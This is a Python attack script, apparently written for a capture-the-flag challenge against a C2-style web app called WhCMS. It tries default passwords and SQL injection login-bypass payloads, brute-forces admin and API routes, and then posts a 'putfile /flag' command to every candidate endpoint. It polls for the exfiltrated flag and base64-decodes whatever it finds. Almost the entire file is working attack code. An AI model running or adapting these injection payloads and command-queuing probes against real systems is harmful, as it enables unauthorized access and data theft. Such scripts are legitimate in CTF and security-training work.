#!/usr/bin/env python3
import re
import sys
import time
import base64
import requests
from urllib.parse import urljoin

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://nhnc2.whale-tw.com:10018"
CMD = "putfile /flag flag.txt"

s = requests.Session()
s.headers.update({
    "User-Agent": "Mozilla/5.0",
})

def show(name, r):
    title = re.search(r"<title>(.*?)</title>", r.text, re.I | re.S)
    title = title.group(1).strip() if title else ""
    print(f"[{r.status_code}] {name} title={title!r} len={len(r.text)} url={r.url}")
    loc = r.headers.get("Location")
    if loc:
        print(f"    Location: {loc}")
    if "Set-Cookie" in r.headers:
        print(f"    Set-Cookie: {r.headers.get('Set-Cookie')}")

def logged_in(r):
    bad = [
        "Sign in - WhCMS",
        '<input name="username"',
        'autocomplete="current-password"',
    ]
    if any(x in r.text for x in bad):
        return False
    if r.status_code in (301, 302, 303, 307, 308):
        return True
    if "dashboard" in r.text.lower() or "admin" in r.text.lower() or "logout" in r.text.lower():
        return True
    return False

payloads = [
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "whcms"),
    ("admin", "WhCMS"),
    ("admin'-- ", "x"),
    ("admin' OR '1'='1'-- ", "x"),
    ("' OR 1=1-- ", "x"),
    ("' OR '1'='1'-- ", "x"),
    ("admin')-- ", "x"),
    ("') OR 1=1-- ", "x"),
]

print("[*] Trying login bypasses...")
authed = False
for u, p in payloads:
    r = s.get(BASE + "/login", params={"username": u, "password": p}, allow_redirects=False)
    show(f"login u={u!r}", r)

    if r.status_code in (301, 302, 303, 307, 308):
        nxt = r.headers.get("Location", "/")
        rr = s.get(urljoin(BASE + "/", nxt))
        show("redirect-follow", rr)
        if logged_in(rr):
            print(f"[+] Login bypass worked: username={u!r} password={p!r}")
            authed = True
            break

    if logged_in(r):
        print(f"[+] Login bypass worked: username={u!r} password={p!r}")
        authed = True
        break

if not authed:
    print("[!] No obvious login bypass found. Continuing unauthenticated route probe anyway.")

routes = [
    "/", "/login", "/admin", "/dashboard", "/panel", "/media", "/upload",
    "/files", "/file", "/images", "/notes", "/members",
    "/c2", "/c2/", "/bots", "/bot", "/agents", "/agent",
    "/tasks", "/task", "/commands", "/command",
    "/api", "/api/", "/api/c2", "/api/bots", "/api/agents",
    "/api/tasks", "/api/task", "/api/commands", "/api/command",
    "/api/poll", "/api/pull", "/api/push", "/api/down", "/api/up",
    "/poll", "/pull", "/push", "/down", "/up",
    "/post/1", "/post/2",
]

print("\n[*] Probing routes...")
interesting = []
for p in routes:
    try:
        r = s.get(BASE + p, timeout=5, allow_redirects=False)
    except Exception as e:
        print(f"[ERR] {p}: {e}")
        continue

    if r.status_code not in (404, 405):
        show(p, r)
        text = r.text.lower()
        if any(x in text for x in ["command", "cmd", "task", "bot", "agent", "upload", "file", "dashboard", "admin"]):
            interesting.append(p)

        forms = re.findall(r"<form.*?</form>", r.text, re.I | re.S)
        for f in forms:
            print("    [form]")
            print("    " + re.sub(r"\s+", " ", f)[:500])

print("\n[+] Interesting pages:")
for p in interesting:
    print("   ", p)

candidate_post_routes = sorted(set(interesting + [
    "/admin", "/dashboard", "/c2", "/commands", "/command", "/tasks", "/task",
    "/api/commands", "/api/command", "/api/tasks", "/api/task",
    "/api/push", "/api/down", "/api/poll", "/api/c2",
]))

payload_variants = [
    ("json-cmd", {"cmd": CMD}),
    ("json-command", {"command": CMD}),
    ("json-task", {"task": CMD}),
    ("json-line", {"line": CMD}),
    ("form-cmd", {"cmd": CMD}),
    ("form-command", {"command": CMD}),
    ("form-task", {"task": CMD}),
    ("form-content", {"content": CMD}),
]

print("\n[*] Trying to queue command:", CMD)
for p in candidate_post_routes:
    for name, data in payload_variants:
        try:
            if name.startswith("json"):
                r = s.post(BASE + p, json=data, timeout=5, allow_redirects=False)
            else:
                r = s.post(BASE + p, data=data, timeout=5, allow_redirects=False)
        except Exception:
            continue

        if r.status_code not in (404, 405, 400):
            print(f"[queue?] {p} {name} -> {r.status_code} len={len(r.text)}")
            print(re.sub(r"\s+", " ", r.text[:300]))

print("\n[*] Polling likely result pages/endpoints for uploaded flag...")
polls = sorted(set(routes + interesting + [
    "/files", "/uploads", "/upload", "/api/files", "/api/uploads",
    "/api/results", "/results", "/api/push", "/api/up", "/up",
]))

for _ in range(20):
    for p in polls:
        try:
            r = s.get(BASE + p, timeout=5)
        except Exception:
            continue
        body = r.text

        if "NHNC{" in body or "flag{" in body or "b64data" in body or "ZmxhZ" in body:
            print(f"\n[+] Hit at {p}:")
            print(body[:2000])

            for m in re.findall(r"[A-Za-z0-9+/=]{20,}", body):
                try:
                    dec = base64.b64decode(m + "===")
                    if b"{" in dec or b"flag" in dec.lower() or b"NHNC" in dec:
                        print("[+] base64 decoded:", dec.decode(errors="replace"))
                except Exception:
                    pass
            sys.exit(0)

    time.sleep(2)

print("[!] No flag/result found yet. Check the printed interesting pages and forms above.")